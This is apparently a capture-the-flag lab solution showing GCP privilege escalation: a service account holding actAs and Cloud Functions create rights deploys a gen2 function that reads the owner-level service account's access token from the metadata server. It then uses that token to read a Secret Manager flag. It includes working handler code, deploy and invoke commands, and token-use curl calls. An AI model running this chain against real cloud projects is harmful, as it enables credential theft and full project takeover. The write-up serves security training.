# Solution: Gen2 Cloud Function Creation with actAs to Admin

If you've spent time around AWS privilege escalation, this attack will feel immediately familiar: it's `iam:PassRole` + `lambda:CreateFunction`, just wearing a GCP costume. GCP's equivalent of PassRole is `iam.serviceAccounts.actAs` -- the permission that lets a principal attach a service account's identity to a new piece of compute. On its own, `actAs` looks harmless; it's the permission you're *supposed* to grant to automation identities so they can run workloads under a dedicated service account instead of their own. The danger only appears when you combine it with the ability to create that compute yourself. At that point, whoever holds both permissions can run arbitrary code as whatever identity they choose to attach -- and any code running inside that compute can reach the local metadata server and simply ask for that identity's OAuth access token.

This lab walks through that exact combination using Cloud Functions. You'll deploy a 2nd-generation Cloud Function -- what Google now brands "Cloud Run functions" in the console, because it's literally built on top of Cloud Run under the hood -- configure it to run as a service account you don't otherwise control, invoke it, and read its stolen access token straight out of the HTTP response. No public exposure, no `setIamPolicy` call, no waiting for anything. Just create, invoke, and read.

## The Challenge

You start as `pl-prod-cf001-start`, a service account with no project-level IAM roles of its own. It can't list Compute Engine instances, can't read Cloud Storage objects outside its own staging bucket, and definitely can't read Secret Manager secrets.

What it *does* have is a set of narrowly-scoped custom-role grants: `iam.serviceAccounts.actAs` on **two** service accounts -- the privileged `pl-prod-cf001-target` (the runtime identity) and the separate minimal `pl-prod-cf001-build` (the Cloud Build build identity) -- plus `cloudfunctions.functions.create`, `cloudfunctions.functions.sourceCodeSet`, `cloudfunctions.operations.get`, and `run.routes.invoke` at the project level. Individually, each of those grants looks like a reasonable automation permission -- deploy functions, attach a service identity to them, invoke them. Together, they're a complete privilege escalation primitive.

The target service account, `pl-prod-cf001-target`, holds `roles/owner` on the project -- GCP's most powerful primitive role. Your job is to find a way to run code as that account.

## Reconnaissance

Confirm your starting identity and its blind spots:

```bash
gcloud auth list --filter=status:ACTIVE --format='value(account)'
# pl-prod-cf001-start@<project_id>.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-gcp-cloudrunservicefunctions-001-flag
# ERROR: (gcloud.secrets.versions.access) PERMISSION_DENIED: Permission
# 'secretmanager.versions.access' denied on resource ...
```

No direct access, as expected. Next, look at what other service accounts exist and what they can do:

```bash
gcloud iam service-accounts list --format='value(email)'

gcloud projects get-iam-policy <project_id> \
  --flatten="bindings[].members" \
  --filter="bindings.members:pl-prod-cf001-target@<project_id>.iam.gserviceaccount.com" \
  --format="table(bindings.role)"
# roles/owner
```

`roles/owner` on `pl-prod-cf001-target`. That's the prize. Now check what your own identity is allowed to do with it:

```bash
gcloud iam service-accounts get-iam-policy \
  pl-prod-cf001-target@<project_id>.iam.gserviceaccount.com
```

The policy includes a binding granting a custom role -- scoped to exactly `iam.serviceAccounts.actAs` -- to your starting service account, and the same role is bound on a second account, `pl-prod-cf001-build`. Those grants mean you're allowed to attach the target as a function's runtime identity *and* the build account as its Cloud Build build identity. And a quick look at your own IAM policy bindings confirms you also hold `cloudfunctions.functions.create`, `cloudfunctions.functions.sourceCodeSet`, `cloudfunctions.operations.get`, and `run.routes.invoke` at the project level. Those grants, taken together, are the entire vulnerability.

## Exploitation

`actAs` on `pl-prod-cf001-target` lets you attach it as the function's runtime identity, and `actAs` on `pl-prod-cf001-build` lets you attach that minimal account as the Cloud Build build identity. `cloudfunctions.functions.create` and `.sourceCodeSet` let you build and deploy the function. And `run.routes.invoke` lets you invoke it directly on its underlying Cloud Run endpoint, with your own starting identity, no public HTTP trigger or `setIamPolicy` change required.

Start by writing a minimal handler that does one thing: read the OAuth access token attached to the compute it's running on, from the local metadata server that every GCP workload exposes.

```python
# main.py
import functions_framework
import urllib.request

METADATA_URL = (
    "http://metadata.google.internal/computeMetadata/v1/"
    "instance/service-accounts/default/token"
)

@functions_framework.http
def exfiltrate_token(request):
    req = urllib.request.Request(METADATA_URL, headers={"Metadata-Flavor": "Google"})
    with urllib.request.urlopen(req) as resp:
        return resp.read()
```

Deploy it as a 2nd-generation Cloud Function, attaching the **target** SA as the runtime identity and the **build** SA as the Cloud Build build identity:

```bash
gcloud functions deploy pl-prod-gcp-cloudrunservicefunctions-001-exfil \
  --gen2 \
  --runtime=python312 \
  --region=<region> \
  --source=. \
  --entry-point=exfiltrate_token \
  --trigger-http \
  --no-allow-unauthenticated \
  --service-account=pl-prod-cf001-target@<project_id>.iam.gserviceaccount.com \
  --build-service-account=projects/<project_id>/serviceAccounts/pl-prod-cf001-build@<project_id>.iam.gserviceaccount.com
```

The `--build-service-account` flag matters: a gen2 deploy builds via Cloud Build and re-checks `actAs` on the build identity, so you need `actAs` on the build SA as well as the runtime SA. Here they're two different accounts (realistic -- nobody gives the `roles/owner` account build duties), so this is genuinely two `actAs` grants. If you omitted it, the build would fall back to the Compute Engine default SA and you'd need `actAs` on *that* instead.

Notice what did *not* happen here: no call to `run.services.create`, no interaction with `run.googleapis.com` permissions at all. Cloud Functions 2nd generation is implemented on Cloud Run internally, but the Cloud Functions v2 API's own internal service agent handles that provisioning on your behalf. Your identity only ever touches `cloudfunctions.functions.*` permissions -- which is exactly why a security tool that models "who can run code as a privileged service account" purely in terms of Cloud Run permissions would miss this path entirely.

Once the function reports `ACTIVE`, invoke it. A gen2 function is served by Cloud Run, so you invoke its HTTPS URL with `run.routes.invoke` — mint an OIDC identity token scoped to the function's URL as audience and send it as a Bearer token (this is the reliable gen2 path; `gcloud functions call --gen2` mishandles impersonated OIDC tokens):

```bash
FUNCTION_URL=$(gcloud functions describe pl-prod-gcp-cloudrunservicefunctions-001-exfil --gen2 --region=<region> --format='value(serviceConfig.uri)')
ID_TOKEN=$(gcloud auth print-identity-token --audiences="$FUNCTION_URL")
curl -H "Authorization: Bearer $ID_TOKEN" "$FUNCTION_URL"
```

You did not need to make the function public. `run.routes.invoke` authorizes your starting identity to invoke the underlying Cloud Run service directly, and the function executes as the target service account regardless of who called it.

## Verification

The response body is a JSON payload containing an `access_token` field -- a short-lived OAuth 2.0 bearer token, minted for `pl-prod-cf001-target`. Save it and confirm the identity switch by attempting something your starting account couldn't do directly:

```bash
EXFILTRATED_TOKEN=$(curl -s -H "Authorization: Bearer $ID_TOKEN" "$FUNCTION_URL" | jq -r '.access_token')

curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project_id>"
```

Where your own credentials would have been denied, the request authorized with the exfiltrated token succeeds -- direct evidence that you're now operating with the target service account's `roles/owner` project permissions.

## Capture the Flag

The CTF flag lives as the latest version of a Secret Manager secret. The target service account holds `roles/owner`, which natively includes `secretmanager.versions.access`. Use the exfiltrated bearer token directly against the REST API:

```bash
curl -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://secretmanager.googleapis.com/v1/projects/<project_id>/secrets/pl-gcp-cloudrunservicefunctions-001-flag/versions/latest:access"
```

This works because `roles/owner` includes `secretmanager.versions.access`, so controlling the target service account is sufficient to read the flag -- no extra grant is needed. The exfiltrated token authenticates as that account, so it carries all of its project-wide `roles/owner` permissions. Unlike a typical impersonation flow, you never had `iam.serviceAccounts.actAs` in a form that lets you run `gcloud ... --impersonate-service-account` interactively for arbitrary commands -- you only had the ability to attach the identity to compute you controlled. The raw bearer token you exfiltrated from that compute is what does the work here.

## What Happened

You escalated from a service account with zero project-level permissions to one holding `roles/owner` -- and from there to a project secret -- by combining grants that look individually reasonable: `actAs` on two service accounts (a runtime identity and a build identity), and the ability to create and invoke a Cloud Function. Neither permission alone would have gotten you anywhere. Together, they let you build a purpose-built credential thief, deploy it so it runs as the privileged target, and invoke it with your own identity.

This pattern is worth internalizing because it generalizes far beyond Cloud Functions. Any GCP compute service that accepts a `--service-account` (or equivalent) flag at creation time -- Compute Engine instances, Cloud Run services, GKE workloads, Cloud Build triggers -- creates the same escalation primitive when paired with `actAs` on a privileged account. And because Cloud Functions 2nd generation happens to be implemented on Cloud Run internally, teams that have carefully locked down `run.services.create` sometimes assume they've covered this surface -- without realizing the Cloud Functions API's own permission set gets you to the exact same place.
